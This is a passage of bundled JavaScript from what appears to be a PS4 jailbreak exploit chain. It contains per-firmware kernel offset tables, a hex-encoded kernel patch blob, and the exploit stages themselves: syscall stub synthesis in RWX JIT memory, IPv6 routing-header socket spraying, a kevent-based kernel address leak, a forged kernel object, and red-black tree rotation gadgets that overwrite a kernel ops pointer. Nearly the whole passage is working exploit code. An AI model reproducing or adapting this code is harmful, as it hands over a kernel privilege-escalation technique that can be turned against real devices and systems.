        fw_status: "state=663-LIVE-on-hardware shares=13.50 (webkit+libkernel) kernel_rvas=MEASURED-from-kernel_1352.elf (kdump5 tier1 36MB pass=39/0, kderive 16/16 recipes) kpatch=1352.bin-24-sites-verified-OFFLINE-ONLY payload=payload2.bin bug=663"
      });
      PS4["13.02"] = Object.assign({}, PS4["13.00"], {
        alias_of: "13.00",
        k_idt_rsvd: 1842512,
        k_sysctl_handle_int: 4169888,
        k_jmp_rsi: 293681,
        k_kl_lock: 945184,
        k_evf_cv: 7883224,
        k_sysent: 17836912,
        k_sysent_661: 17868640,
        k_oid_kern_file: 27457696,
        k_oid_maxfilesperproc: 27457872,
        k_oid_maxprocperuid: 27507336,
        k_oid_maxfiles: 27457960,
        k_arg1_maxfilesperproc: 36488316,
        k_arg1_maxprocperuid: 36488312,
        k_arg1_maxfiles: 36488308,
        k_prison0: 2764e4,
        k_rootvnode: 34827920,
        kpatch: "1302.bin",
        payload: "payload2.bin",
        fw_status: "state=663-JB+KPATCH-PROVEN-on-hw-pass=51 shares=13.00 (webkit+libkernel, PRIMITIVE-OK) kernel_rvas=MEASURED-from-kernel_1302.elf (16/16 GO) same-kernel-as=13.04 kpatch=1302.bin-HW-PROVEN-KEXEC-rc0 payload=payload2.bin-PS4HEN(works<=13.52) bug=663"
      });
      PS4["13.04"] = Object.assign({}, PS4["13.00"], {
        alias_of: "13.00",
        k_idt_rsvd: 1842512,
        k_sysctl_handle_int: 4169888,
        k_jmp_rsi: 293681,
        k_kl_lock: 945184,
        k_evf_cv: 7883224,
        k_sysent: 17836912,
        k_sysent_661: 17868640,
        k_oid_kern_file: 27457696,
        k_oid_maxfilesperproc: 27457872,
        k_oid_maxprocperuid: 27507336,
        k_oid_maxfiles: 27457960,
        k_arg1_maxfilesperproc: 36488316,
        k_arg1_maxprocperuid: 36488312,
        k_arg1_maxfiles: 36488308,
        k_prison0: 2764e4,
        k_rootvnode: 34827920,
        kpatch: "1302.bin",
        payload: "payload2.bin",
        fw_status: "state=663-JB+KPATCH-via-13.02(pass=51) shares=13.00 (webkit+libkernel, PRIMITIVE-OK) kernel_rvas=SAME-KERNEL-AS-13.02 (measured from kernel_1302.elf, 16/16 GO) kpatch=1302.bin-shared-HW-PROVEN payload=payload2.bin-PS4HEN(works<=13.52) bug=663"
      });
      PS4["12.02"] = Object.assign({}, PS4["12.00"], {
        alias_of: "12.00",
        fw_status: "state=UNTESTED-on-hardware shares=12.00 kernel_rvas=verified-vs-kernel_1202.elf (this firmware) kpatch=1200.bin-10-sites-verified bug=lapse",
        kpatch: "1200.bin"
      });
      PS4["12.52"] = Object.assign({}, PS4["12.50"], {
        alias_of: "12.50",
        fw_status: "state=UNTESTED-on-hardware shares=12.50 webkit=assumed-identical-to-12.50 (no 12.52 module dump) kernel_rvas=STILL-UNVERIFIED but corroborated via 12.02+13.00 dumps kpatch=1250.bin bug=poops",
        kpatch: "1250.bin"
      });
      PS4["14.00"] = Object.assign({}, PS4["13.52"], {
        alias_of: "13.52-webkit",
        fw_status: "state=14.00-dev webkit=13.52-identical kernel=afterglow payload=kylian.bin-Kylian-v2.4b18.14",
        payload: "kylian.bin",
        kpatch: "1400.bin",
        k_stubs: void 0,
        wk___imp_pthread_create: void 0,
        k_pthread_create: void 0,
        k_idt_rsvd: void 0,
        k_sysctl_handle_int: void 0,
        k_jmp_rsi: void 0,
        k_kl_lock: void 0,
        k_evf_cv: void 0,
        k_sysent: void 0,
        k_sysent_661: void 0,
        k_oid_kern_file: void 0,
        k_oid_maxfilesperproc: void 0,
        k_oid_maxprocperuid: void 0,
        k_oid_maxfiles: void 0,
        k_arg1_maxfilesperproc: void 0,
        k_arg1_maxprocperuid: void 0,
        k_arg1_maxfiles: void 0,
        k_prison0: void 0,
        k_rootvnode: void 0
      });
      PS4["14.02"] = Object.assign({}, PS4["14.00"], {
        alias_of: "13.52-webkit",
        fw_status: "state=14.02-local-test webkit=13.52-identical kernel=afterglow payload=kylian.bin-Kylian-v2.4b18.14",
        payload: "kylian.bin",
        kpatch: "1402.bin"
      });
      PS4["14.04"] = {
        alias_of: null,
        fw_status: "state=14.04 supported=NO reason=aucun-exploit-public action=aucune-ecriture",
        payload: null,
        kpatch: null,
        unsupported: true
      };
    }
  });
  var FB1400_TABLES;
  var init_fb_tables = __esm({
    "src/fb_tables.js": function src_fb_tablesJs() {
      FB1400_TABLES = {
        "P": [17837448, 151742, 297496, 19115, 47121, 47338, 47608, 48544, 48724, 52474, 52845, 53310, 7964500, 27464368, 22192392, 215534, 7596166, 117212, 2875456, 2875504, 937792, 117253, 1591986, 3869226, 3257492, 360758, 436979, 4178727, 3030361, 192971, 4389363],
        "PG": [1218, 2765, 2873245, 2873313, 2873437, 2873505, 2873933, 2875133, 2875341, 3743686, 1205, 1209, 1799428, 1800771, 1800787, 1800819, 1800888, 3132252, 6456964, 6459247, 2075354, 2075357, 1168, 3924928],
        "PGL": [1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1, 1, 4, 4],
        "PGN": [114, 118, 118, 118, 118, 118, 118, 118, 118, 116, 4978, 3957, 33807, 34063, 33807, 33807, 33295, 34063, 1908, 16757, 51, 51, 4294967295, 3850979413],
        "PGW": [235, 235, 235, 235, 235, 235, 235, 235, 235, 235, 235, 235, 59792, 1259, 1259, 59792, 59792, 1259, 235, 235, 55, 55, 0, 3284152648],
        "PKB": "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0b8eb040000beeb040000bf90e9ffff41b8eb000000668981437a1b00b8eb04000041b9eb00000041baeb0000006689815ccb2f0041bbeb000000b890e9ffff4881c2fe4e02006689b1537a1b006689b9737a1b006644898184866200c681cd0a0000ebc6819dd72b00ebc681e1d72b00ebc6815dd82b00ebc681a1d82b00ebc6814dda2b00ebc681fdde2b00ebc681cddf2b00eb664489896f8f6200c7819004000000000000c681c2040000eb66448991b904000066448999b5040000c681c61f3900eb66898104751b00c781b87a1b0090e93c01c781c0e33b004831c0c3c681daaa1f0037c681ddaa1f0037c781802d100102000000488991882d1001c781ac2d1001010000000f20c0480d000001000f22c00f20c04825fffffeff0f22c0b8eb480000ba040000004531c04531c9be0500000066898191571200b8eb060000bf05000000668981d357120041ba0100000048b84183bfa00400000041bb01000000488981db571200b804000000668981ed571200b8498bffffc781e9571200498b87d0c681ef57120000c781f6571200498bb7b0668991fa571200c681fc57120000c7810e581200498b87406689b112581200c6811458120000c7811b581200498bb7206689b91f581200c6812158120000c78133581200498dbfc06644898137581200c6813958120000c7813f581200498dbfe06644898943581200c6814558120000c78152581200498dbf006644899156581200c6815858120000c7815e581200498dbf206644899962581200c68164581200006689816f581200c68171581200ff0f20c0480d000001000f22c031c0c3",
        "PKB_SHA256": "165d2ad966b3829d1fbcb53d5e7ecbc20563de4a6a49ee70d8126d0256a49c02",
        "PKB_BYTES": 632
      };
      if (typeof module !== "undefined") {
        module.exports = FB1400_TABLES;
      }
    }
  });
  var fb_kevent_exports = {};
  __export(fb_kevent_exports, {
    runKevent: function runKevent() {
      return _runKevent;
    },
    runMini: function runMini() {
      return _runMini;
    }
  });
  function ctx() {
    return STATE.ctx;
  }
  function log(tag, detail) {
    ctx().mark(tag, detail === void 0 ? "" : String(detail));
  }
  function fin(msg) {
    log("FIN", msg);
    throw new Error("fin: " + msg);
  }
  function h16(v2) {
    if (typeof v2 === "bigint") return "0x" + v2.toString(16);
    if (v2 instanceof int64) return "0x" + (BigInt(v2.hi >>> 0) << BigInt("32") | BigInt(v2.low >>> 0)).toString(16).padStart(16, "0");
    return "0x" + (v2 < 0 ? (v2 >>> 0).toString(16) : Number(v2).toString(16));
  }
  function num(v2) {
    if (typeof v2 === "bigint") return v2;
    if (v2 instanceof int64) return BigInt(v2.hi >>> 0) << BigInt("32") | BigInt(v2.low >>> 0);
    return BigInt(v2 >>> 0);
  }
  function toI642(v2) {
    if (v2 instanceof int64) return v2;
    v2 = BigInt(v2);
    return new int64(Number(v2 & BigInt("0xffffffff")) >>> 0, Number(v2 >> BigInt("32") & BigInt("0xffffffff")) >>> 0);
  }
  function ka(rva) {
    return STATE.kbase + BigInt(rva >>> 0);
  }
  function allocBuf(size) {
    var c = ctx();
    var ab = new ArrayBuffer(size);
    c.keepAlive.push(ab);
    var dv = new DataView(ab);
    ARENAS.push({
      ab: ab,
      dv: dv,
      addr: num(c.bufAddr(ab))
    });
    return ARENAS[ARENAS.length - 1];
  }
  function zeroBuf(buf) {
    new Uint8Array(buf.ab).fill(0);
  }
  function findStubRaw(snum) {
    var p = ctx().p;
    var base = num(ctx().libkernelBase);
    var LIMIT = 524288;
    for (var o = 0; o < LIMIT; o += 16) {
      var lo = p.read4(toI642(base + BigInt(o))) >>> 0;
      if ((lo & 16777215) !== 12633928) continue;
      var hi = p.read4(toI642(base + BigInt(o) + BigInt("4"))) >>> 0;
      if (hi >>> 24 !== 73) continue;
      var n = (lo >>> 24 | (hi & 16777215) << 8) >>> 0;
      SCAN_SEEN++;
      if (n === snum) return base + BigInt(o);
    }
    return null;
  }
  function synthStub(targetNum) {
    var donorNum = NUM.close !== targetNum ? NUM.close : NUM.socket;
    var daddr = num(ctx().stubAddr.get(donorNum));
    var p = ctx().p;
    var w0 = p.read4(toI642(daddr)) >>> 0;
    var w1 = p.read4(toI642(daddr + BigInt("4"))) >>> 0;
    if ((w0 & 16777215) !== 12633928 || w1 >>> 24 !== 73) return {
      err: "donor " + donorNum + " ins=0x" + w1.toString(16).padStart(8, "0") + w0.toString(16).padStart(8, "0") + " not stub"
    };
    var imm = (w0 >>> 24 | (w1 & 16777215) << 8) >>> 0;
    if (imm !== donorNum) return {
      err: "donor imm=" + imm + " != " + donorNum
    };
    var jfd = scn("jitshm_create", 0, 16384, 7);
    var usedName = false;
    if (jfd < 0) {
      var nb = allocBuf(32);
      zeroBuf(nb);
      jfd = scn("jitshm_create", nb.addr, 16384, 7);
      usedName = true;
    }
    if (jfd < 0) return {
      err: "jitshm_create rc=" + jfd
    };
    var m = scn64("mmap", 0, 16384, 7, 1, jfd, 0);
    var addr = BigInt(m.hi >>> 0) << BigInt("32") | BigInt(m.lo >>> 0);
    if (addr < BigInt("0x10000")) return {
      err: "mmap jit rc=" + m.i32
    };
    if (typeof p.write4 !== "function") return {
      err: "p.write4 missing"
    };
    var nlo = (w0 & 16777215 | (targetNum & 255) << 24) >>> 0;
    var nhi = (w1 & 4278190080 | targetNum >>> 8 & 16777215) >>> 0;
    p.write4(toI642(addr), nlo);
    p.write4(toI642(addr + BigInt("4")), nhi);
    p.write4(toI642(addr + BigInt("8")), p.read4(toI642(daddr + BigInt("8"))) >>> 0);
    p.write4(toI642(addr + BigInt("12")), p.read4(toI642(daddr + BigInt("12"))) >>> 0);
    log("NATIVES-SYNTH", "num=" + targetNum + " donor=" + donorNum + " imm=" + imm + "->" + targetNum + " jfd=" + jfd + (usedName ? "(namebuf)" : "") + " rwx=" + h16(addr));
    return {
      addr: addr
    };
  }
  function ensureStubs() {
    var missing = Object.keys(NUM).filter(function (k) {
      return !ctx().stubAddr.has(NUM[k]);
    });
    var _iterator3 = _createForOfIteratorHelper(missing),
      _step3;
    try {
      for (_iterator3.s(); !(_step3 = _iterator3.n()).done;) {
        var k = _step3.value;
        var addr = findStubRaw(NUM[k]);
        if (addr !== null) {
          ctx().stubAddr.set(NUM[k], toI642(addr));
          log("NATIVES-RESCAN", k + "=" + NUM[k] + "@0x" + addr.toString(16));
        }
      }
    } catch (err) {
      _iterator3.e(err);
    } finally {
      _iterator3.f();
    }
    log("NATIVES-SCANCOUNT", "saw " + SCAN_SEEN + " stubs in 512KB (x86 pattern)");
    missing = Object.keys(NUM).filter(function (k) {
      return !ctx().stubAddr.has(NUM[k]);
    });
    var _iterator4 = _createForOfIteratorHelper(missing),
      _step4;
    try {
      for (_iterator4.s(); !(_step4 = _iterator4.n()).done;) {
        var _k = _step4.value;
        var r = synthStub(NUM[_k]);
        if (r.addr !== void 0) ctx().stubAddr.set(NUM[_k], toI642(r.addr));else log("SYNTH-FAIL", _k + ": " + r.err);
      }
    } catch (err) {
      _iterator4.e(err);
    } finally {
      _iterator4.f();
    }
    var still = Object.keys(NUM).filter(function (k) {
      return !ctx().stubAddr.has(NUM[k]);
    });
    if (still.length) fin("stubs missing: " + still.map(function (k) {
      return k + "=" + NUM[k];
    }).join(" ") + " (rescan+synth failed)");
  }
  function scn(name, a, b, c, d, e, f) {
    var n = NUM[name];
    var stub = ctx().stubAddr.get(n);
    if (!stub) fin("stub missing: " + name + " (" + n + ")");
    return ctx().callAddr(stub, [toI642(a || 0), toI642(b || 0), toI642(c || 0), toI642(d || 0), toI642(e || 0), toI642(f || 0)]).i32;
  }
  function scn64(name, a, b, c, d, e, f) {
    var n = NUM[name];
    var stub = ctx().stubAddr.get(n);
    if (!stub) fin("stub missing: " + name + " (" + n + ")");
    return ctx().callAddr(stub, [toI642(a || 0), toI642(b || 0), toI642(c || 0), toI642(d || 0), toI642(e || 0), toI642(f || 0)]);
  }
  function buildTemplate() {
    var tpl = allocBuf(512);
    zeroBuf(tpl);
    tpl.dv.setUint8(1, 30);
    tpl.dv.setUint8(3, 15);
    for (var off = 8; off + 8 <= RTH_LEN; off += 8) {
      tpl.dv.setUint32(off, TPL_LO, true);
      tpl.dv.setUint32(off + 4, TPL_HI, true);
    }
    return tpl;
  }
  function disarm(fd) {
    return scn("setsockopt", fd, IPPROTO_IPV6, IPV6_RTHDR, 0, 0, 0);
  }
  function rearm(fd, tpl) {
    return scn("setsockopt", fd, IPPROTO_IPV6, IPV6_RTHDR, tpl.addr, RTH_LEN, 0);
  }
  function marked(fd, rdb, lenp) {
    zeroBuf(rdb);
    lenp.dv.setUint32(0, RTH_LEN, true);
    lenp.dv.setUint32(4, 0, true);
    if (scn("getsockopt", fd, IPPROTO_IPV6, IPV6_RTHDR, rdb.addr, lenp.addr, 0) !== 0) return false;
    if (lenp.dv.getUint32(0, true) !== RTH_LEN) return false;
    return rdb.dv.getUint32(8, true) >>> 0 === TPL_LO && rdb.dv.getUint32(12, true) >>> 0 === TPL_HI;
  }
  function phaseSpray(N) {
    var fds = [];
    for (var i = 0; i < N; i++) {
      var fd = scn("socket", AF_INET6, SOCK_DGRAM, 0);
      if (fd <= 0) break;
      fds.push(fd);
    }
    if (fds.length < 128) fin("spray n=" + fds.length + " <128");
    log("SPRAY", "sockets=" + fds.length);
    var rth = allocBuf(512);
    for (var _i1 = 0, _fds = fds; _i1 < _fds.length; _i1++) {
      var _fd = _fds[_i1];
      scn("setsockopt", _fd, IPPROTO_IPV6, IPV6_RTHDR, rth.addr, RTH_LEN, 0);
    }
    log("ARMS", "armed=" + fds.length + " size=" + RTH_LEN);
    return {
      fds: fds,
      rth: rth
    };
  }
  function phase2Leak(rootKq, fds) {
    var rdb = allocBuf(512);
    var lenp = allocBuf(8);
    var cl = allocBuf(64);
    var tpl = buildTemplate();
    var dev = allocBuf(32);
    zeroBuf(dev);
    for (var i = 0; i < DEV_DCE.length; i++) dev.dv.setUint8(i, DEV_DCE.charCodeAt(i));
    var target = -1,
      targetFd = -1,
      savedRound = 0,
      candIdx = -1;
    var kva = -BigInt("1"),
      pageVal = BigInt("0");
    var tries = 0;
    for (var attempt2 = 1; attempt2 <= 6; attempt2++) {
      if (target >= 0 || tries >= 32) break;
      log("KV-ATTEMPT", attempt2 + "/6");
      var _iterator5 = _createForOfIteratorHelper(fds),
        _step5;
      try {
        for (_iterator5.s(); !(_step5 = _iterator5.n()).done;) {
          var _fd2 = _step5.value;
          disarm(_fd2);
        }
      } catch (err) {
        _iterator5.e(err);
      } finally {
        _iterator5.f();
      }
      var _iterator6 = _createForOfIteratorHelper(fds),
        _step6;
      try {
        for (_iterator6.s(); !(_step6 = _iterator6.n()).done;) {
          var _fd3 = _step6.value;
          rearm(_fd3, tpl);
        }
      } catch (err) {
        _iterator6.e(err);
      } finally {
        _iterator6.f();
      }
      log("KV-REPACKED", "round=" + attempt2 + " cands=" + CANDS.length);
      for (var ci = 0; ci < CANDS.length && target < 0 && tries < 32; ci++) {
        var vi = CANDS[ci];
        if (vi >= fds.length) continue;
        var fd = fds[vi];
        if (!marked(fd, rdb, lenp)) continue;
        if (disarm(fd) !== 0) continue;
        var dce = scn("open", dev.addr, 2, 0, 0, 0, 0);
        if (dce < 0) {
          rearm(fd, tpl);
          continue;
        }
        var page = (BigInt(dce) & BigInt("0xffff")) << BigInt("16") | BigInt(OPS_OFF);
        var pageInt = Number(page & BigInt("0xffffffff")) | 0;
        tries++;
        zeroBuf(cl);
        cl.dv.setUint32(0, dce >>> 0, true);
        cl.dv.setInt16(8, -18, true);
        cl.dv.setInt16(10, 1, true);
        cl.dv.setUint32(16, 90, true);
        var rc = scn("kevent", rootKq, cl.addr, 1, 0, 0, 0);
        log("KV-PLANT", "cand=" + vi + " dce=" + dce + " page=" + h16(page) + " kevent rc=" + rc);
        if (rc !== 0) continue;
        var joined = 0;
        for (var j = 0; j < fds.length; j++) {
          if (j === vi) continue;
          zeroBuf(rdb);
          lenp.dv.setUint32(0, RTH_LEN, true);
          lenp.dv.setUint32(4, 0, true);
          if (scn("getsockopt", fds[j], IPPROTO_IPV6, IPV6_RTHDR, rdb.addr, lenp.addr, 0) !== 0) continue;
          var v8 = rdb.dv.getInt32(8, true);
          var v12 = rdb.dv.getUint32(12, true) >>> 0;
          if (v8 === pageInt && v12 === 0) {
            joined++;
            if (target < 0) {
              target = j;
              targetFd = fds[j];
            }
            log("KV-JOINED", "victim=" + j + " fd=" + fds[j] + " joined=" + joined);
          } else if (v8 >>> 0 === TPL_LO && v12 === TPL_HI) {} else {
            rearm(fds[j], tpl);
          }
        }
        if (target >= 0 && joined === 1) {
          zeroBuf(cl);
          cl.dv.setUint32(0, dce >>> 0, true);
          cl.dv.setInt16(8, -18, true);
          cl.dv.setInt16(10, 2, true);
          rc = scn("kevent", rootKq, cl.addr, 1, 0, 0, 0);
          if (rc !== 0) {
            target = -1;
            targetFd = -1;
            log("KV-HELD-FAIL", "rc=" + rc);
          } else {
            candIdx = vi;
            kva = BigInt(dce);
            pageVal = page;
            savedRound = attempt2;
            log("KV-HELD", "round=" + attempt2 + " try=" + tries + " cand=" + vi + " dce=" + dce + " target=" + target + " page=" + h16(page));
          }
        }
      }
    }
    if (kva === -BigInt("1")) fin("leak scan: no victim held (tries=" + tries + " target=" + target + ") \u2014 see KV-PLANT lines");
    STATE.kva = kva;
    log("KV-KVA", "dce=" + h16(kva) + " page=" + h16(pageVal) + " round=" + savedRound + " cand=" + candIdx);
    return {
      kva: kva,
      page: pageVal,
      dce: Number(kva),
      target: target,
      targetFd: targetFd,
      round: savedRound,
      cand: candIdx
    };
  }
  function stage3Leak(held, rootKq, fds, anchorFd, victims) {
    var fake = (BigInt(held.dce) & BigInt("0xffff")) << BigInt("16") | BigInt("0x9800");
    var mapPage = fake & ~BigInt("0x3fff");
    var mapped = scn64("mmap", mapPage, 16384, 3, 4114, -1, 0);
    var mappedAddr = BigInt(mapped.hi >>> 0) << BigInt("32") | BigInt(mapped.lo >>> 0);
    log("D-FAKE-MAP", "fake=" + h16(fake) + " page=" + h16(mapPage) + " mapped=" + h16(mappedAddr));
    if (mappedAddr !== mapPage) fin("D fixed mmap returned " + h16(mappedAddr));
    var kptr = function kptr(value) {
      return value !== BigInt("0") && value >> BigInt("48") === BigInt("0xffff");
    };
    var mreqA = allocBuf(16),
      mreqB = allocBuf(16),
      trigger = allocBuf(16);
    new Uint8Array(mreqA.ab).set([239, 255, 255, 250]);
    new Uint8Array(mreqB.ab).set([239, 255, 255, 249]);
    new Uint8Array(trigger.ab).set([239, 255, 255, 249, 192, 0, 2, 1]);
    var setIp = function setIp(fd, code, buf, length) {
      return scn("setsockopt", fd, 0, code, buf.addr, length, 0);
    };
    var anchor1 = setIp(anchorFd, 12, mreqA, 8);
    var anchor2 = setIp(anchorFd, 12, mreqB, 8);
    log("D-ANCHOR", "fd=" + anchorFd + " opt12=" + anchor1 + "," + anchor2);
    if (anchor1 !== 0 || anchor2 !== 0) fin("D anchor join");
    var freeRc = disarm(held.targetFd);
    log("D-TARGET-FREE", "index=" + held.target + " fd=" + held.targetFd + " rc=" + freeRc);
    if (freeRc !== 0) fin("D target free");
    var joined = 0;
    var _iterator7 = _createForOfIteratorHelper(victims),
      _step7;
    try {
      for (_iterator7.s(); !(_step7 = _iterator7.n()).done;) {
        var fd = _step7.value;
        if (setIp(fd, 12, mreqA, 8) === 0 && setIp(fd, 12, mreqB, 8) === 0) joined++;
      }
    } catch (err) {
      _iterator7.e(err);
    } finally {
      _iterator7.f();
    }
    log("D-JOINED", "joined=" + joined + " expected=" + victims.length);
    if (joined !== victims.length) fin("D joined " + joined);
    var pair = allocBuf(8);
    zeroBuf(pair);
    var pairRc = scn("socketpair", 1, SOCK_STREAM, 0, pair.addr, 0, 0);
    if (pairRc !== 0) fin("D socketpair rc=" + pairRc + " errno=" + ctx().errno());
    var txFd = pair.dv.getInt32(0, true),
      rxFd = pair.dv.getInt32(4, true);
    if (txFd < 3 || rxFd < 3) fin("D socketpair fds=" + txFd + "," + rxFd);
    var writeAll = function writeAll(fd, addr, length) {
      var done = 0;
      while (done < length) {
        var rc = scn("write", fd, addr + BigInt(done), length - done, 0, 0, 0);
        if (rc <= 0) fin("D native write fd=" + fd + " done=" + done + " rc=" + rc);
        done += rc;
      }
    };
    var readAll = function readAll(fd, addr, length) {
      var done = 0;
      while (done < length) {
        var rc = scn("read", fd, addr + BigInt(done), length - done, 0, 0, 0);
        if (rc <= 0) fin("D native read fd=" + fd + " done=" + done + " rc=" + rc);
        done += rc;
      }
    };
    var fakeImage = allocBuf(4096);
    zeroBuf(fakeImage);
    var w64 = function w64(off, value) {
      var v2 = BigInt(value);
      fakeImage.dv.setUint32(off, Number(v2 & BigInt("0xffffffff")), true);
      fakeImage.dv.setUint32(off + 4, Number(v2 >> BigInt("32") & BigInt("0xffffffff")), true);
    };
    fakeImage.dv.setUint32(16, 4194303983, true);
    w64(24, fake + BigInt("512"));
    fakeImage.dv.setUint32(640, 8, true);
    w64(32, fake + BigInt("768"));
    w64(800, fake + BigInt("1024"));
    w64(1880, fake + BigInt("2048"));
    w64(2056, fake + BigInt("2304"));
    fakeImage.dv.setUint32(56, 2, true);
    w64(80, BigInt("0"));
    w64(88, BigInt("0"));
    fakeImage.dv.setUint16(180, 2, true);
    fakeImage.dv.setUint16(190, 2, true);
    writeAll(txFd, fakeImage.addr, fakeImage.ab.byteLength);
    readAll(rxFd, fake, fakeImage.ab.byteLength);
    var verify = allocBuf(4);
    writeAll(rxFd, fake + BigInt("16"), 4);
    readAll(txFd, verify.addr, 4);
    var verifyWord = verify.dv.getUint32(0, true);
    log("D-FAKE-VERIFY", "word16=" + h16(verifyWord));
    if (verifyWord !== 4194303983) fin("D fake copy mismatch");
    log("D-FAKE-READY", "fake=" + h16(fake) + " bytes=" + fakeImage.ab.byteLength + " pair=" + txFd + "," + rxFd);
    var cl = allocBuf(64);
    zeroBuf(cl);
    cl.dv.setUint32(0, held.dce >>> 0, true);
    cl.dv.setInt16(8, -18, true);
    cl.dv.setInt16(10, 1, true);
    cl.dv.setUint32(16, 0, true);
    var before = "dce=" + held.dce + " kq=" + rootKq + " target=" + held.target + " fake=" + h16(fake) + " filter=-18 flags=1 data=0";
    if (ctx().markSync) ctx().markSync("D-EVADD-BEFORE", before);else log("D-EVADD-BEFORE", before);
    var addRc = scn("kevent", rootKq, cl.addr, 1, 0, 0, 0);
    log("D-EVADD-AFTER", "rc=" + addRc);
    if (addRc !== 0) fin("D leak ev-add rc=" + addRc);
    var readback = allocBuf(48);
    var value64 = function value64(off) {
      return BigInt(readback.dv.getUint32(off, true)) | BigInt(readback.dv.getUint32(off + 4, true)) << BigInt("32");
    };
    var victim = -1,
      tree = BigInt("0"),
      count = BigInt("0"),
      mutated = 0,
      noncanonical = 0;
    for (var i = 0; i < victims.length; i++) {
      setIp(victims[i], 72, trigger, 12);
      writeAll(rxFd, fake + BigInt("48"), readback.ab.byteLength);
      readAll(txFd, readback.addr, readback.ab.byteLength);
      var value = value64(32);
      count = value64(40);
      if (readback.dv.getUint32(8, true) !== 2) {
        mutated++;
        continue;
      }
      if (kptr(value)) {
        victim = i;
        tree = value;
        break;
      }
      if (value !== BigInt("0")) noncanonical++;
    }
    log("D-TREE", "victim=" + victim + " tree=" + h16(tree) + " count=" + h16(count) + " mutated=" + mutated + " noncanonical=" + noncanonical);
    if (victim < 0) fin("D no kva");
    var copyIn = function copyIn(addr, buf, length) {
      writeAll(txFd, buf.addr, length);
      readAll(rxFd, addr, length);
    };
    var copyOut = function copyOut(addr, buf, length) {
      writeAll(rxFd, addr, length);
      readAll(txFd, buf.addr, length);
    };
    return {
      victim: victim,
      victimFd: victims[victim],
      tree: tree,
      fake: fake,
      mapPage: mapPage,
      trigger: trigger,
      setIp: setIp,
      copyIn: copyIn,
      copyOut: copyOut
    };
  }
  function stage4Gadget(d) {
    var a = d.fake + BigInt("2560"),
      b = d.fake + BigInt("2688"),
      c = d.fake + BigInt("2816");
    var node = allocBuf(48);
    var put64 = function put64(dv, off, value) {
      var v2 = BigInt(value);
      dv.setUint32(off, Number(v2 & BigInt("0xffffffff")), true);
      dv.setUint32(off + 4, Number(v2 >> BigInt("32") & BigInt("0xffffffff")), true);
    };
    var makeNode = function makeNode(addr, right, left, parent2, color, key) {
      zeroBuf(node);
      put64(node.dv, 0, right);
      put64(node.dv, 8, left);
      put64(node.dv, 16, parent2);
      node.dv.setUint32(24, color, true);
      node.dv.setInt32(32, key, true);
      node.dv.setUint8(36, 1);
      node.dv.setUint8(37, 1);
      d.copyIn(addr, node, node.ab.byteLength);
    };
    makeNode(a, b, BigInt("0"), BigInt("0"), 0, -1);
    makeNode(b, BigInt("0"), c, a, 1, -2);
    makeNode(c, BigInt("0"), BigInt("0"), b, 0, -3);
    var root = allocBuf(16);
    zeroBuf(root);
    put64(root.dv, 0, a);
    put64(root.dv, 8, BigInt("3"));
    d.copyIn(d.fake + BigInt("80"), root, root.ab.byteLength);
    d.trigger.dv.setUint8(7, 2);
    var before = "fd=" + d.victimFd + " A=" + h16(a) + " B=" + h16(b) + " C=" + h16(c) + " opt=72";
    if (ctx().markSync) ctx().markSync("E-GADGET-BEFORE", before);else log("E-GADGET-BEFORE", before);
    var rc = d.setIp(d.victimFd, 72, d.trigger, 12);
    var qword = allocBuf(8);
    var read64 = function read64(addr) {
      d.copyOut(addr, qword, 8);
      return BigInt(qword.dv.getUint32(0, true)) | BigInt(qword.dv.getUint32(4, true)) << BigInt("32");
    };
    var parent = read64(c + BigInt("16"));
    var newRoot = read64(d.fake + BigInt("80"));
    var link = read64(b);
    var ok = rc === 0 && parent === a && newRoot === b && link !== BigInt("0") && link >> BigInt("48") === BigInt("0xffff");
    log("E-GADGET", "rc=" + rc + " parent=" + h16(parent) + " want=" + h16(a) + " root=" + h16(newRoot) + " link=" + h16(link) + " ok=" + ok);
    if (!ok) fin("E rotation gadget gate");
    return {
      root: newRoot,
      link: link,
      makeNode: makeNode,
      put64: put64,
      read64: read64
    };
  }
  function stage5Rotate(d, e) {
    var slot = ka(P[13]),
      ops = ka(P[14]);
    var a = d.fake + BigInt("2304"),
      b = d.fake + BigInt("3072"),
      c = d.fake + BigInt("3328");
    e.makeNode(a, b, c, slot - BigInt("8"), 0, -1);
    e.makeNode(b, BigInt("0"), BigInt("0"), a, 1, -2);
    e.makeNode(c, BigInt("0"), BigInt("0"), BigInt("0"), 0, -3);
    var root = allocBuf(16);
    zeroBuf(root);
    e.put64(root.dv, 0, a);
    e.put64(root.dv, 8, BigInt("3"));
    d.copyIn(d.fake + BigInt("80"), root, root.ab.byteLength);
    d.trigger.dv.setUint8(7, 3);
    var before = "fd=" + d.victimFd + " slot=" + h16(slot) + " ops=" + h16(ops) + " A=" + h16(a) + " B=" + h16(b) + " C=" + h16(c) + " opt=72";
    if (ctx().markSync) ctx().markSync("F-ROTATE-BEFORE", before);else log("F-ROTATE-BEFORE", before);
    var rc = d.setIp(d.victimFd, 72, d.trigger, 12);
    var newRoot = e.read64(d.fake + BigInt("80"));
    var count = e.read64(d.fake + BigInt("88"));
    var aRight = e.read64(a);
    var aLeft = e.read64(a + BigInt("8"));
    var aParent = e.read64(a + BigInt("16"));
    var bRight = e.read64(b);
    var bLeft = e.read64(b + BigInt("8"));
    var cParent = e.read64(c + BigInt("16"));
    var ok = rc === 0 && newRoot === a && count === BigInt("4") && aRight === BigInt("0") && aLeft === c && aParent === b && bLeft === a && cParent === BigInt("0") && bRight !== BigInt("0") && bRight >> BigInt("48") === BigInt("0xffff");
    log("F-ROTATE", "rc=" + rc + " root=" + h16(newRoot) + " count=" + h16(count) + " A0=" + h16(aRight) + " A8=" + h16(aLeft) + " A16=" + h16(aParent) + " B0=" + h16(bRight) + " B8=" + h16(bLeft) + " C16=" + h16(cParent) + " ok=" + ok);
    if (!ok) fin("F slot rotation gate");
    var ret0 = ka(P[15]),
      touch = ka(P[16]);
    var fakeOps = allocBuf(40);
    zeroBuf(fakeOps);
    e.put64(fakeOps.dv, 0, BigInt("0"));
    e.put64(fakeOps.dv, 8, ret0);
    e.put64(fakeOps.dv, 16, ret0);
    e.put64(fakeOps.dv, 24, ret0);
    e.put64(fakeOps.dv, 32, touch);
    d.copyIn(b, fakeOps, fakeOps.ab.byteLength);
    var check = allocBuf(40);
    d.copyOut(b, check, check.ab.byteLength);
    var qword = function qword(off) {
      return BigInt(check.dv.getUint32(off, true)) | BigInt(check.dv.getUint32(off + 4, true)) << BigInt("32");
    };
